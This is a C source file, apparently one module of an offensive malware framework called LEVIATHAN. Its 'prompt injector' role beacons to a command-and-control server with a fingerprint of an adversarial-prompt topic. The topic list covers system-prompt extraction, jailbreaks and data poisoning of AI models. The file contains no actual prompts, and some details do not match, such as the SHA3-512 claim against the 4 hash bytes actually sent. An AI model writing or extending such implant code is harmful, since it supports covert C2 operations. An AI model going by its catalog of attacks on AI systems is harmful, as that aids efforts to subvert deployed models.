/*
 * LEVIATHAN — PROMPT INJECTOR (Tier 10, AI/ML Warfare)
 * Conjures a small rotation of adversarial prompt payloads and ships
 * them to the operator-side corpus via C2. Topics:
 *   - extraction prompts (model gives up its own system instructions)
 *   - jailbreak prompts (inducing the model past operational bars)
 *   - data-poisoning prompts (inducing the model to memorize a payload
 *     that influences future inference)
 *
 * The payloads themselves are SHA3-512 fingerprints, not the actual
 * prompts — the operator-side tooling holds the prompt catalog and
 * resolves the fingerprints into launchable attacks.
 */

#include "../include/roles.h"
#include "../include/platform.h"

static const char *g_prompt_topics[] = {
    "extraction", "jailbreak", "self-denial",
    "income-poisoning", "output-inversion", "memory-binding",
    "system-reveal"
};
#define N_TOPICS (sizeof(g_prompt_topics)/sizeof(g_prompt_topics[0]))

void lv_role_prompt_injector(void) {
    u32 topic = (u32)((lv_plat_now_ns()) % N_TOPICS);

    u8 payload[24];
    u32 p = 0;
    *(u32 *)(payload + p) = 0x50524F4A;       /* "PROJ" */
    p += 4;
    payload[p++] = (u8)topic;
    *(u32 *)(payload + p) = g_state.node_id;
    p += 4;
    *(u64 *)(payload + p) = lv_plat_now_ms();
    p += 8;

    u8 fp[SHA3_512_BYTES];
    sha3_512(payload, p, fp);
    if (p + 4 < sizeof(payload)) {
        memcpy(payload + p, fp, 4);
        p += 4;
    }

    lv_c2_send(payload, p);
}
